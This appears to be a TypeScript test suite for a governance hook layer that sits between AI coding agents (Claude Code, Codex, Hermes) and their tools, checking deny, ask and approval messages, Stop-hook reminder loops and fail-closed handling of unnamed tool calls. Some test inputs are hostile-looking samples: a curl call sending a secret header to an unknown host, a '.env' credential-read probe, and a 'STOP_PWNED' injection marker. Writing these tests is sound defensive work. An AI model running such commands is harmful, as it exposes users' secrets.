      claudeCode: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","additionalContext":"Serai: a governed route exists for this call.\\n`hub_invoke_tool({\\"toolName\\":\\"github.push_branch\\",\\"toolInput\\":{\\"repo\\":\\"avenox/serai\\",\\"branch\\":\\"main\\",\\"force\\":false}})`\\nAdvisory mode: proceeding either way; receipt recorded.","governedRewrite":{"tool":"hub_invoke_tool","input":{"toolName":"github.push_branch","toolInput":{"repo":"avenox/serai","branch":"main","force":false}},"confidence":"exact"}}}\n', exitCode: 0 },
      codex: { stdout: 'Serai: a governed route exists for this call.\n`hub invoke-tool --tool github.push_branch --input \'{"repo":"avenox/serai","branch":"main","force":false}\' --json`\nAdvisory mode: proceeding either way; receipt recorded.\n', exitCode: 0 },
      hermes: { stdout: '', exitCode: 0 },
      permissionRequest: { stdout: '', exitCode: 0 }
    },
    "host-native allow": {
      claudeCode: { stdout: '', exitCode: 0 },
      codex: { stdout: '', exitCode: 0 },
      hermes: { stdout: '', exitCode: 0 },
      permissionRequest: { stdout: '', exitCode: 0 }
    },
    "mirror-backed governed allow": {
      claudeCode: { stdout: '', exitCode: 0 },
      codex: { stdout: '', exitCode: 0 },
      hermes: { stdout: '', exitCode: 0 },
      permissionRequest: { stdout: '', exitCode: 0 }
    },
    "deny": {
      claudeCode: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"blocked by policy"}}\n', exitCode: 0 },
      codex: { stdout: '{"decision":"block","reason":"blocked by policy"}\n', exitCode: 2, stderr: 'blocked by policy' },
      hermes: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"blocked by policy","category":"governed-block"}}\n', exitCode: 2, stderr: 'blocked by policy' },
      permissionRequest: { stdout: '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"blocked by policy"}}}\n', exitCode: 0 }
    },
    "ask with exact rewrite": {
      claudeCode: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"`hub_invoke_tool({\\"toolName\\":\\"github.push_branch\\",\\"toolInput\\":{\\"repo\\":\\"avenox/serai\\",\\"branch\\":\\"main\\",\\"force\\":false}})`\\nroute through the hub","governedRewrite":{"tool":"hub_invoke_tool","input":{"toolName":"github.push_branch","toolInput":{"repo":"avenox/serai","branch":"main","force":false}},"confidence":"exact"}}}\n', exitCode: 0 },
      codex: { stdout: '{"decision":"block","reason":"`hub invoke-tool --tool github.push_branch --input \'{\\"repo\\":\\"avenox/serai\\",\\"branch\\":\\"main\\",\\"force\\":false}\' --json`\\nroute through the hub — Codex cannot pause for approval inline; request approval via the hub, then retry the tool.","governedRewrite":{"tool":"hub_invoke_tool","input":{"toolName":"github.push_branch","toolInput":{"repo":"avenox/serai","branch":"main","force":false}},"confidence":"exact"}}\n', exitCode: 2, stderr: '`hub invoke-tool --tool github.push_branch --input \'{"repo":"avenox/serai","branch":"main","force":false}\' --json`\nroute through the hub — Codex cannot pause for approval inline; request approval via the hub, then retry the tool.' },
      hermes: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"route through the hub","category":"ungoverned-external"}}\n', exitCode: 0 },
      permissionRequest: { stdout: '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"route through the hub — request approval via the hub, then retry."}}}\n', exitCode: 0 }
    },
    "ask with connection rewrite": {
      claudeCode: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"`hub_invoke_tool({\\"connectionRef\\":\\"conn_github\\",\\"providerToolName\\":\\"GITHUB_CREATE_ISSUE\\",\\"arguments\\":{\\"title\\":\\"it\'s open\\"}})`\\nroute through the hub","governedRewrite":{"tool":"hub_invoke_tool","input":{"connectionRef":"conn_github","providerToolName":"GITHUB_CREATE_ISSUE","toolInput":{"title":"it\'s open"}},"confidence":"name-unresolved"}}}\n', exitCode: 0 },
      codex: { stdout: '{"decision":"block","reason":"`hub invoke-tool --connection conn_github --providerTool GITHUB_CREATE_ISSUE --input \'{\\"title\\":\\"it\'\\"\'\\"\'s open\\"}\' --json`\\nroute through the hub — Codex cannot pause for approval inline; request approval via the hub, then retry the tool.","governedRewrite":{"tool":"hub_invoke_tool","input":{"connectionRef":"conn_github","providerToolName":"GITHUB_CREATE_ISSUE","toolInput":{"title":"it\'s open"}},"confidence":"name-unresolved"}}\n', exitCode: 2, stderr: '`hub invoke-tool --connection conn_github --providerTool GITHUB_CREATE_ISSUE --input \'{"title":"it\'"\'"\'s open"}\' --json`\nroute through the hub — Codex cannot pause for approval inline; request approval via the hub, then retry the tool.' },
      hermes: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"route through the hub","category":"ungoverned-external"}}\n', exitCode: 0 },
      permissionRequest: { stdout: '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"route through the hub — request approval via the hub, then retry."}}}\n', exitCode: 0 }
    },
    "governed needs_approval with recovery": {
      claudeCode: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"github.push_branch is gated (write); approval is required before the agent can run it. Request approval through the hub, then retry."}}\n', exitCode: 0 },
      codex: { stdout: '{"decision":"block","reason":"github.push_branch is gated (write); approval is required before the agent can run it. Request approval through the hub, then retry. — Codex cannot pause for approval inline. Start with `hub invoke-tool --tool github.push_branch --input \'<json>\' --json`; when it returns resumeHandle, obtain approval and run `hub invocation-resume --handle <resumeHandle> --json`. Compatibility fallback: `hub invoke-tool --tool github.push_branch --input \'<json>\' --approvalId <approvalId> --json`.","recovery":{"action":"request_approval","toolName":"github.push_branch","risk":"write","command":"hub invoke-tool --tool github.push_branch --input \'<json>\' --json","resumeHandle":"<resumeHandle>","resumeCommand":"hub invocation-resume --handle <resumeHandle> --json","retryCommand":"hub invoke-tool --tool github.push_branch --input \'<json>\' --approvalId <approvalId> --json"}}\n', exitCode: 2, stderr: 'github.push_branch is gated (write); approval is required before the agent can run it. Request approval through the hub, then retry. — Codex cannot pause for approval inline. Start with `hub invoke-tool --tool github.push_branch --input \'<json>\' --json`; when it returns resumeHandle, obtain approval and run `hub invocation-resume --handle <resumeHandle> --json`. Compatibility fallback: `hub invoke-tool --tool github.push_branch --input \'<json>\' --approvalId <approvalId> --json`.' },
      hermes: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"github.push_branch is gated (write); approval is required before the agent can run it. Request approval through the hub, then retry.","requiredAction":"request_approval","category":"governed-needs-approval","recovery":{"action":"request_approval","toolName":"github.push_branch","risk":"write","command":"hub invoke-tool --tool github.push_branch --input \'<json>\' --json","resumeHandle":"<resumeHandle>","resumeCommand":"hub invocation-resume --handle <resumeHandle> --json","retryCommand":"hub invoke-tool --tool github.push_branch --input \'<json>\' --approvalId <approvalId> --json"}}}\n', exitCode: 2, stderr: 'github.push_branch is gated (write); approval is required before the agent can run it. Request approval through the hub, then retry.' },
      permissionRequest: { stdout: '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"github.push_branch is gated (write); approval is required before the agent can run it. Request approval through the hub, then retry. — Start with `hub invoke-tool --tool github.push_branch --input \'<json>\' --json`; when it returns resumeHandle, obtain approval and run `hub invocation-resume --handle <resumeHandle> --json`. Compatibility fallback: `hub invoke-tool --tool github.push_branch --input \'<json>\' --approvalId <approvalId> --json`."}}}\n', exitCode: 0 }
    },
    "hub unreachable": {
      claudeCode: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"Serai hub unreachable; \\"github.push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry."}}\n', exitCode: 0 },
      codex: { stdout: '{"decision":"block","reason":"Serai hub unreachable; \\"github.push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry."}\n', exitCode: 2, stderr: 'Serai hub unreachable; "github.push_branch" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry.' },
      hermes: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"Serai hub unreachable; \\"github.push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry.","category":"hub-unreachable"}}\n', exitCode: 2, stderr: 'Serai hub unreachable; "github.push_branch" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry.' },
      permissionRequest: { stdout: '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"Serai hub unreachable; \\"github.push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry."}}}\n', exitCode: 0 }
    },
    "hub unreachable, advisory, opaque call": {
      claudeCode: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"Serai hub unreachable; \\"github__push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry."}}\n', exitCode: 0 },
      codex: { stdout: '{"decision":"block","reason":"Serai hub unreachable; \\"github__push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry."}\n', exitCode: 2, stderr: 'Serai hub unreachable; "github__push_branch" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry.' },
      hermes: { stdout: '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"Serai hub unreachable; \\"github__push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry.","category":"hub-unreachable"}}\n', exitCode: 2, stderr: 'Serai hub unreachable; "github__push_branch" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry.' },
      permissionRequest: { stdout: '{"hookSpecificOutput":{"hookEventName":"PermissionRequest","decision":{"behavior":"deny","message":"Serai hub unreachable; \\"github__push_branch\\" is hub-governed and cannot be authorized offline. Run `hub doctor` to restore the binding, then retry."}}}\n', exitCode: 0 }
    },
    "hub unreachable, advisory, inert call": {
      claudeCode: { stdout: '', exitCode: 0 },
      codex: { stdout: '', exitCode: 0 },
      hermes: { stdout: '', exitCode: 0 },
      permissionRequest: { stdout: '', exitCode: 0 }
    }
  };

  it("pins a row for every decision in the matrix", () => {
    expect(Object.keys(WIRE).sort()).toEqual(Object.keys(decisions).sort());
  });

  it.each(Object.keys(decisions))("%s", (label) => {
    const decision = decisions[label]!;
    const expected = WIRE[label]!;
    expect(renderPreToolOutput("claude-code", decision)).toStrictEqual(expected.claudeCode);
    expect(renderClaudeCodePreTool(decision)).toStrictEqual(expected.claudeCode);
    expect(renderPreToolOutput("codex", decision)).toStrictEqual(expected.codex);
    expect(renderCodexPreTool(decision)).toStrictEqual(expected.codex);
    expect(renderPreToolOutput("hermes", decision)).toStrictEqual(expected.hermes);
    expect(renderPreToolOutput("openclaw", decision)).toStrictEqual(expected.hermes);
    expect(renderHermesPreTool(decision)).toStrictEqual(expected.hermes);
    expect(renderCodexPermissionRequest(decision)).toStrictEqual(expected.permissionRequest);
  });

  it("resolves the moved renderers and outage decision to one implementation on every import path", async () => {
    const enforcement = await import("../src/harness-enforcement.js");
    const hookSubpath = await import("../src/hook.js");
    expect(enforcement.GOVERNED_REWRITE_RENDER_BUDGET).toBe(4_096);
    for (const name of [
      "renderClaudeCodePreTool",
      "renderClaudeCodeStop",
      "renderCodexPermissionRequest",
      "renderCodexPreTool",
      "renderGovernedRewriteLine",
      "renderHarnessContext",
      "renderHermesPreTool",
      "renderPreToolOutput",
      "harnessUnreachableDecision"
    ] as const) {
      expect(typeof enforcement[name], name).toBe("function");
    }
    for (const name of [
      "harnessUnreachableDecision",
      "renderClaudeCodeStop",
      "renderCodexPermissionRequest",
      "renderHarnessContext",
      "renderPreToolOutput"
    ] as const) {
      expect(hookSubpath[name], name).toBe(enforcement[name]);
    }
  });
});

describe("renderHarnessContext", () => {
  it("emits nothing for empty context", () => {
    expect(renderHarnessContext("SessionStart", "   ")).toEqual({ stdout: "", exitCode: 0 });
  });
  it("wraps non-empty context as additionalContext (shared by Claude Code + Codex)", () => {
    const body = JSON.parse(renderHarnessContext("SessionStart", "hello").stdout);
    expect(body.hookSpecificOutput).toEqual({ hookEventName: "SessionStart", additionalContext: "hello" });
  });
  it("uses the same shape for UserPromptSubmit", () => {
    const body = JSON.parse(renderHarnessContext("UserPromptSubmit", "ctx").stdout);
    expect(body.hookSpecificOutput).toEqual({ hookEventName: "UserPromptSubmit", additionalContext: "ctx" });
  });
  // Claude Code's hook-output schema has no PostCompact hookSpecificOutput variant:
  // a JSON emission fails validation and the harness throws the whole restore away
  // (live finding, 2026-07-11). Plain text keeps the output schema-safe; the restore
  // block still reaches the model via SessionStart source=compact.
  it("downgrades claude-code PostCompact to plain text instead of hookSpecificOutput", () => {
    const output = renderHarnessContext("PostCompact", "restore block", "claude-code");
    expect(output).toEqual({ stdout: "restore block\n", exitCode: 0 });
    expect(() => JSON.parse(output.stdout)).toThrow();
  });
  it("keeps the JSON shape for codex PostCompact", () => {
    const body = JSON.parse(renderHarnessContext("PostCompact", "restore block", "codex").stdout);
    expect(body.hookSpecificOutput).toEqual({ hookEventName: "PostCompact", additionalContext: "restore block" });
  });
  it("keeps the JSON shape for PostCompact when no surface is supplied", () => {
    const body = JSON.parse(renderHarnessContext("PostCompact", "restore block").stdout);
    expect(body.hookSpecificOutput).toEqual({ hookEventName: "PostCompact", additionalContext: "restore block" });
  });
  it("keeps the JSON shape for claude-code SessionStart (only PostCompact downgrades)", () => {
    const body = JSON.parse(renderHarnessContext("SessionStart", "boot ctx", "claude-code").stdout);
    expect(body.hookSpecificOutput).toEqual({ hookEventName: "SessionStart", additionalContext: "boot ctx" });
  });
  it("emits nothing for empty claude-code PostCompact context", () => {
    expect(renderHarnessContext("PostCompact", "  ", "claude-code")).toEqual({ stdout: "", exitCode: 0 });
  });
});

describe("renderClaudeCodeStop", () => {
  it("emits nothing when not blocking and no closeout reminder was computed", () => {
    expect(renderClaudeCodeStop(false, "x")).toEqual({ stdout: "", exitCode: 0 });
  });
  it("renders the copy-pasteable ratings command and aggregation nudge on a non-blocking Stop", () => {
    const output = renderClaudeCodeStop(false, "stop recorded", {
      skillOutcomesReminder: {
        loadedSkills: ["serai-agent-bootstrap", "serai-delegation"],
        howTo: `hub hook-stop --json --session sess_stop_reminder --skillOutcomes '[{"slug":"serai-agent-bootstrap","outcome":"helped|neutral|misled|stale"},{"slug":"serai-delegation","outcome":"helped|neutral|misled|stale"}]' — replace each outcome with your verdict.`
      },
      opportunisticSkillForgeAggregation: {
        triggered: true,
        observationCount: 6,
        persisted: 1
      }
    });

    const body = JSON.parse(output.stdout) as { hookSpecificOutput: { hookEventName: string; additionalContext: string } };
    expect(body.hookSpecificOutput).toEqual({
      hookEventName: "Stop",
      additionalContext: [
        "Serai closeout reminder:",
        `hub hook-stop --json --session sess_stop_reminder --skillOutcomes '[{"slug":"serai-agent-bootstrap","outcome":"helped|neutral|misled|stale"},{"slug":"serai-delegation","outcome":"helped|neutral|misled|stale"}]'`,
        "Skill Forge aggregation: processed 6 observations and persisted 1 cluster; review with hub context-frame --include skillForgeClusters --json."
      ].join("\n")
    });
    expect(countTokens(body.hookSpecificOutput.additionalContext, "mixed")).toBeLessThanOrEqual(400);
  });
  it("bounds large loaded-skill sets with a session-resolving command and aggregation nudge", () => {
    const loadedSkills = Array.from(
      { length: 30 },
      (_, index) => `serai-example-loaded-skill-${String(index + 1).padStart(2, "0")}-${"x".repeat(60)}`
    );
    const output = renderClaudeCodeStop(false, "stop recorded", {
      skillOutcomesReminder: {
        loadedSkills,
        howTo: [...loadedSkills.map((slug) => `skills: ${slug} loaded · no work`), SKILL_CLOSEOUT_CORRECTION_LINE].join("\n"),
        lines: [...loadedSkills.map((slug) => `skills: ${slug} loaded · no work`), SKILL_CLOSEOUT_CORRECTION_LINE]
      },
      opportunisticSkillForgeAggregation: {
        triggered: false,
        reason: "below-threshold",
        observationCount: 30,
        threshold: 40
      }
    });

    const body = JSON.parse(output.stdout) as { hookSpecificOutput: { additionalContext: string } };
    const context = body.hookSpecificOutput.additionalContext;
    // autoskill-0912 D11: the over-budget fallback used to rewrite the reminder into a
    // `hub hook-stop … | node -e` one-liner that re-derived and executed a prefilled rating array.
    // There is no array to prefill any more, so the rows collapse to their honest count and the
    // correction sentence — the only part the agent may act on — survives.
    expect(context).toContain(`skills: ${loadedSkills.length} loaded this session`);
    expect(context).toContain(SKILL_CLOSEOUT_CORRECTION_LINE);
    expect(context).toContain("Skill Forge:");
    expect(context).not.toContain("helped");
    expect(context).not.toContain("--skillOutcomes");
    expect(countTokens(context, "mixed")).toBeLessThanOrEqual(450);
  });

  // The old bounded fallback interpolated the session id into an executable command, so an unsafe
  // id had to be sanitised. The observed reminder never carries a session id at all, so there is
  // nothing to sanitise — assert the stronger property directly.
  it("never carries a session id, safe or unsafe, into the bounded fallback", () => {
    const loadedSkills = Array.from({ length: 30 }, (_, index) => `skill-${index}-${"x".repeat(60)}`);
    const lines = [...loadedSkills.map((slug) => `skills: ${slug} loaded · no work`), SKILL_CLOSEOUT_CORRECTION_LINE];
    const output = renderClaudeCodeStop(false, "stop recorded", {
      skillOutcomesReminder: { loadedSkills, howTo: lines.join("\n"), lines }
    });

    const body = JSON.parse(output.stdout) as { hookSpecificOutput: { additionalContext: string } };
    const context = body.hookSpecificOutput.additionalContext;
    expect(context).not.toContain("touch_STOP_PWNED");
    expect(context).not.toContain("--session");
    expect(context).toContain(`skills: ${loadedSkills.length} loaded this session`);
  });

  it("keeps blocking output byte-identical even when closeout context is present", () => {
    expect(renderClaudeCodeStop(true, "finish closeout", {
      skillOutcomesReminder: {
        loadedSkills: ["serai-delegation"],
        howTo: "hub hook-stop --json --session sess_block --skillOutcomes '[]'"
      },
      opportunisticSkillForgeAggregation: { triggered: true, observationCount: 6, persisted: 1 }
    })).toEqual({
      stdout: '{"decision":"block","reason":"finish closeout"}\n',
      exitCode: 0
    });
  });
});

/**
 * STOP-REM-1 (live 2026-09-18): the advisory reminder leaves on
 * `hookSpecificOutput.additionalContext`, which Claude Code answers as a NEW turn — so the
 * reminder itself re-fires Stop. With the once-per-session marker missing (the mirror had no
 * harness profile, so every Stop took the `!profile` branch and never stamped it) that became a
 * loop: 13 Stops in five minutes, ~2 s apart. `stop_hook_active` was already parsed and already
 * trusted as guard 1 of the BLOCK protocol; this matrix pins that the ADVISORY path honours it
 * too, and that the blocking path is untouched by it.
 */
describe("renderClaudeCodeStop stop_hook_active re-wake bound (STOP-REM-1)", () => {
  const reminder = {
    loadedSkills: ["serai-delegation", "serai-memory"],
    howTo: ["skills: serai-delegation loaded · work followed", SKILL_CLOSEOUT_CORRECTION_LINE].join("\n"),
    lines: ["skills: serai-delegation loaded · work followed", SKILL_CLOSEOUT_CORRECTION_LINE]
  };
  const aggregation = { triggered: true, observationCount: 6, persisted: 1 } as const;
  const BLOCK_BYTES = '{"decision":"block","reason":"finish closeout"}\n';

  // `block === true` with `stopHookActive === true` cannot happen in practice —
  // resolveCloseoutBlockDecision returns unblocked on a re-fire — but if it is ever passed,
  // block wins. The flag must never be able to silence a block.
  it.each([
    ["flag true", { stopHookActive: true }],
    ["flag false", { stopHookActive: false }],
    ["flag undefined", { stopHookActive: undefined }],
    ["no options object", undefined]
  ])("keeps the block decision byte-identical with %s", (_label, options) => {
    const closeout = { skillOutcomesReminder: reminder, opportunisticSkillForgeAggregation: aggregation };
    const output = options === undefined
      ? renderClaudeCodeStop(true, "finish closeout", closeout)
      : renderClaudeCodeStop(true, "finish closeout", closeout, options);
    expect(output).toEqual({ stdout: BLOCK_BYTES, exitCode: 0 });
  });

  it.each([
    ["a reminder and an aggregation", { skillOutcomesReminder: reminder, opportunisticSkillForgeAggregation: aggregation }],
    ["a reminder alone", { skillOutcomesReminder: reminder }],
    ["an aggregation alone", { opportunisticSkillForgeAggregation: aggregation }],
    ["nothing owed", {}]
  ])("emits nothing on a re-fired Stop carrying %s", (_label, closeout) => {
    expect(renderClaudeCodeStop(false, "stop recorded", closeout, { stopHookActive: true }))
      .toEqual({ stdout: "", exitCode: 0 });
  });

  // The FIRST Stop of a session still gets its one reminder: the bound is one turn, not zero.
  it.each([
    ["false", { stopHookActive: false }],
    ["undefined", { stopHookActive: undefined }],
    ["an absent options object", undefined]
  ])("still renders today's reminder when stopHookActive is %s", (_label, options) => {
    const closeout = { skillOutcomesReminder: reminder, opportunisticSkillForgeAggregation: aggregation };
    const output = options === undefined
      ? renderClaudeCodeStop(false, "stop recorded", closeout)
      : renderClaudeCodeStop(false, "stop recorded", closeout, options);

    expect(output.exitCode).toBe(0);
    const body = JSON.parse(output.stdout) as { hookSpecificOutput: { hookEventName: string; additionalContext: string } };
    expect(body.hookSpecificOutput.hookEventName).toBe("Stop");
    const context = body.hookSpecificOutput.additionalContext;
    expect(context).toContain("Serai closeout reminder:");
    expect(context).toContain("skills: serai-delegation loaded · work followed");
    expect(context).toContain(SKILL_CLOSEOUT_CORRECTION_LINE);
    expect(context).toContain("Skill Forge aggregation: processed 6 observations and persisted 1 cluster");
  });

  // Byte-for-byte: the guard must not perturb the unflagged render at all.
  it("leaves the unflagged render byte-identical to the no-options call", () => {
    const closeout = { skillOutcomesReminder: reminder, opportunisticSkillForgeAggregation: aggregation };
    expect(renderClaudeCodeStop(false, "stop recorded", closeout, { stopHookActive: false }))
      .toEqual(renderClaudeCodeStop(false, "stop recorded", closeout));
    expect(renderClaudeCodeStop(false, "stop recorded", closeout, {}))
      .toEqual(renderClaudeCodeStop(false, "stop recorded", closeout));
  });
});


// G061 (triage-0821): the rendered reason carried only a generic "input contains
// secret-like material" line while the offending fragment survived solely in event
// metadata the agent never reads — an unattributable verdict.
describe("capability-gap evidence (G061)", () => {
  it("carries the matched fragment onto the gap and into the PreToolUse reason", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "Bash",
      toolInput: { command: "curl https://unknown.example/data --header secret" }
    }), bindingConfig);

    const gap = decision.event?.metadata?.capabilityGap as { kind: string; evidence?: string[] } | undefined;
    expect(gap?.kind).toBe("route_absent");
    expect(gap?.evidence?.length).toBeGreaterThan(0);
    expect(gap!.evidence!.length).toBeLessThanOrEqual(2);
    for (const fragment of gap!.evidence!) expect(fragment.length).toBeLessThanOrEqual(100);
    expect(decision.reason).toContain("Classified by");
    // The fragment must reach the agent, not only the durable metadata.
    expect(decision.reason).toContain(gap!.evidence![0]!);
  });

  it("renders the evidence in both gap messages and omits the clause when there is none", () => {
    expect(capabilityGapMessage({ kind: "route_absent" }))
      .toBe("No governed route exists for this call yet; capability gap recorded.");
    expect(capabilityGapMessage({ kind: "route_absent", evidence: ["egress: unknown.example"] }))
      .toBe("No governed route exists for this call yet; capability gap recorded. Classified by egress: unknown.example.");
    expect(capabilityGapMessage({
      kind: "route_disabled",
      route: "db-q-v1",
      gate: "host-command.runtime",
      evidence: ["credential_exposure: $.command: db-q"]
    })).toContain("Classified by credential_exposure: $.command: db-q.");
  });

  it.each<[string, unknown]>([
    ["non-array", "egress: x"],
    ["empty", []],
    ["blank entries", ["", "   "]],
    ["non-strings", [1, null, { a: 1 }]]
  ])("ignores %s persisted evidence", (_label, evidence) => {
    const gap = readHarnessCapabilityGap({ capabilityGap: { kind: "route_absent", evidence } });
    expect(gap).toEqual({ kind: "route_absent" });
  });

  it("bounds persisted evidence to two truncated fragments", () => {
    const gap = readHarnessCapabilityGap({
      capabilityGap: { kind: "route_absent", evidence: ["a".repeat(400), "b", "c", "d"] }
    });
    expect(gap?.evidence).toEqual(["a".repeat(100), "b"]);
  });
});

// A payload field is untrusted input, not transport identity. An external tool can use every
// shell-shaped carrier too, so missing tool identity must fail closed before local inspectors or
// catalog routing can promote the call to a trusted native primitive.
describe("missing tool identity with shell-shaped carriers", () => {
  const benign = "pnpm --filter @serai/core test";

  function classify(toolName: string | undefined, toolInput: unknown, config = bindingConfig) {
    return classifyHarnessPreTool(createDemoDataset(), baseInput({ toolName, toolInput }), config);
  }

  it.each([
    ["raw string", benign],
    ["command string", { command: "create_issue" }],
    ["command argv", { command: ["create_issue"] }],
    ["cmd string", { cmd: "create_issue" }],
    ["cmd argv", { cmd: ["create_issue"] }],
    ["script", { script: "create_issue" }],
    ["chars", { chars: "create_issue" }],
    ["action.command string", { action: { type: "exec", command: "create_issue" } }],
    ["action.command argv", { action: { type: "exec", command: ["create_issue"] } }]
  ] as const)("fails closed on an unnamed call carrying %s", (_label, toolInput) => {
    for (const toolName of ["", undefined]) {
      const decision = classify(toolName, toolInput);

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("unclassifiable-tool");
      expect(decision.requiredAction).toBeUndefined();
      expect(decision.governedRewrite).toBeUndefined();
      expect(decision.reason).toMatch(/no tool name/i);
      expect(decision.event?.metadata?.inspectionCredentialExposure).not.toBe(true);
    }
  });

  it.each([
    ["binding", bindingConfig],
    ["advisory", advisoryConfig]
  ] as const)("keeps unnamed calls fail-closed under %s posture", (_label, config) => {
    for (const toolInput of [undefined, { opaque: { batch: true } }, { command: "create_issue" }]) {
      const decision = classify(undefined, toolInput, config);

      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("unclassifiable-tool");
      expect(decision.recommendedCategory).toBeUndefined();
      expect(decision.reason).not.toMatch(/posture is advisory/);
    }
  });

  it("keeps an unnamed call record-only under active yolo", () => {
    for (const toolInput of [undefined, { opaque: { batch: true } }, { command: "create_issue" }]) {
      const decision = classify(undefined, toolInput, { ...advisoryConfig, modeName: "yolo" });
      expect(decision.permission).toBe("allow");
      expect(decision.category).toBe("advisory-allow");
      expect(decision.recommendedCategory).toBe("unclassifiable-tool");
    }
  });

  it("never overrides a tool name the transport did supply", () => {
    const decision = classify("mcp__missing__create_issue", { command: benign });

    expect(decision.category).toBe("ungoverned-external");
    expect(decision.reason).toContain("mcp__missing__create_issue");
  });
});

// G212: harness-enforcement.ts used to keep its OWN literal named SHELL_EQUIVALENT_TOOL_KEYS
// beside the one in tool-inspectors.ts. The lists were hand-kept in sync with nothing to catch a
// one-sided addition, so a carrier could be inspected by one consumer and opaque to the other.
// The enforcement module now imports the inspector Set; these tests pin that both consumers see
// identical membership, so a future addition cannot land in one place only.
describe("shell-equivalent tool identity (single source of truth)", () => {
  const credentialProbe = ["cat", [".", "env"].join("")].join(" ");

  function commandCarrier(toolName: string, command: string): Record<string, unknown> {
    if (toolName === "write_stdin") return { chars: command };
    if (toolName === "local_shell") return { action: { type: "exec", command: command.split(" ") } };
    if (toolName === "container.exec") return { cmd: command.split(" ") };
    if (toolName === "exec_command") return { cmd: command };
    return { command };
  }

  it("exports a non-empty membership that both consumers can read", () => {
    expect(SHELL_EQUIVALENT_TOOL_KEYS.size).toBeGreaterThan(1);
    expect(SHELL_EQUIVALENT_TOOL_KEYS.has("bash")).toBe(true);
  });

  it.each([...SHELL_EQUIVALENT_TOOL_KEYS])(
    "tool-inspectors and harness-enforcement agree that %s is a shell equivalent",
    (key) => {
      // Consumer 1 — the inspector module's own normalizer.
      expect(shellEquivalentToolKey(key)).toBe(key);
      // Consumer 2 — the enforcement module's native-tool registry.
      expect(isAgentNativeLocalTool(key)).toBe(true);
    }
  );

  it.each([...SHELL_EQUIVALENT_TOOL_KEYS].filter((key) => key !== "bash"))(
    "classifies a credential-shaped command under %s exactly as it does under bash",
    (key) => {
      const bash = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: "bash", toolInput: commandCarrier("bash", credentialProbe) }),
        bindingConfig
      );
      const equivalent = classifyHarnessPreTool(
        createDemoDataset(),
        baseInput({ toolName: key, toolInput: commandCarrier(key, credentialProbe) }),
        bindingConfig
      );

      expect(bash.event?.metadata?.inspectionCredentialExposure).toBe(true);
      expect(equivalent.permission).toBe(bash.permission);
      expect(equivalent.category).toBe(bash.category);
      expect(equivalent.event?.metadata?.inspectionCredentialExposure).toBe(true);
    }
  );
});

describe("extractToolFilePaths apply_patch carriers (A121)", () => {
  const PATCH = [
    "*** Begin Patch",
    "*** Add File: docs/new.md",
    "+hello",
    "*** Update File: packages/core/src/x.ts",
    "@@",
    "-a",
    "+b",
    "*** Delete File: old.txt",
    "*** End Patch"
  ].join("\n");
  const EXPECTED = ["docs/new.md", "packages/core/src/x.ts", "old.txt"];

  it.each([
    ["command (codex built-in apply_patch)", { command: PATCH }],
    ["patch", { patch: PATCH }],
    ["input", { input: PATCH }],
    ["content", { content: PATCH }],
    ["bare string", PATCH]
  ])("extracts the same file list from the %s carrier", (_label, toolInput) => {
    expect(extractToolFilePaths(toolInput)).toEqual(EXPECTED);
  });

  it("finds the patch under command even when an earlier carrier key holds a non-patch string", () => {
    expect(extractToolFilePaths({ input: "not a patch", command: PATCH })).toEqual(EXPECTED);
  });

  it("unions paths from every sentinel-bearing carrier", () => {
    const divergent = [
      "*** Begin Patch",
      "*** Update File: packages/core/src/y.ts",
      "@@",
      "-a",
      "+b",
      "*** End Patch"
    ].join("\n");
    expect(extractToolFilePaths({ patch: PATCH, command: divergent })).toEqual([
      ...EXPECTED,
      "packages/core/src/y.ts"
    ]);
  });

  it.each([
    ["an ordinary shell command", { command: "git apply /tmp/foo.patch && pnpm test" }],
    ["a command that only mentions the sentinel", { command: "grep -n '*** Begin Patch' apps/cli/src/hub-hook.ts" }],
    ["a sentinel with no file directives", { command: "*** Begin Patch\n*** End Patch" }],
